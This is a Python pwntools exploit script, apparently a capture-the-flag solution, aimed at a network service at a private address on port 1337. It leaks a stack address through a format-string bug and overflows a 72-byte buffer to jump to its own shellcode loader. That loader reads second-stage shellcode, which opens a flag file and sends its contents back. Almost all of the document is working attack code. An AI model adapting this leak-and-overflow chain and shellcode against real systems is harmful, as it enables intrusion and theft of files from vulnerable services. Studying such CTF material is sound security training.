from pwn import *

context.arch = 'amd64'
# context.log_level = 'debug'

def run_stage(payload_stage2):
    p = remote('10.42.77.10', 1337)
    
    # --- LEAK & LOOP ---
    leak_payload = b"%1$p.A".ljust(72, b"a") + b"\xa7"
    p.sendafter(b"move: ", leak_payload)
    p.recvuntil(b"0x")
    buffer_addr = int(p.recvuntil(b".A")[:-2], 16)
    p.recvuntil(b"move: ")
    
    # --- LOADER (STAGE 1) ---
    stage1 = asm("""
        xor edi, edi
        mov rsi, rsp
        xor edx, edx
        mov dh, 0x10
        xor eax, eax
        syscall
        jmp rsp
    """)
    payload = stage1.ljust(72, b"\x90") + p64(buffer_addr)
    p.send(payload.ljust(96, b"\x90"))
    
    # --- BẮN STAGE 2 ---
    sleep(0.5)
    p.send(b"\x90" * 32 + payload_stage2)
    return p

flag_filename = "flagm5eJllzNN3E3DIBAmwuiWWDyWcqnsOpGz3pannFU.txt"

read_flag_asm = asm(f"""
    /* 1. openat(AT_FDCWD, "{flag_filename}", O_RDONLY) */
    mov rdi, -100
    lea rsi, [rip + flagname]
    xor rdx, rdx
    mov rax, 257
    syscall

    /* 2. sendfile(1, fd, 0, 0x1000) */
    mov rsi, rax
    mov rdi, 1
    xor rdx, rdx
    mov r10, 0x1000
    mov rax, 40
    syscall

    /* 3. exit(0) */
    xor rdi, rdi
    mov rax, 60
    syscall

flagname:
    .asciz "{flag_filename}"
""")

# Chạy Payload đọc Flag
p3 = run_stage(read_flag_asm)

try:
    out = p3.recvall(timeout=3)
    print(out.decode('utf-8', 'ignore'))
except Exception as e:
    print("Output:", e)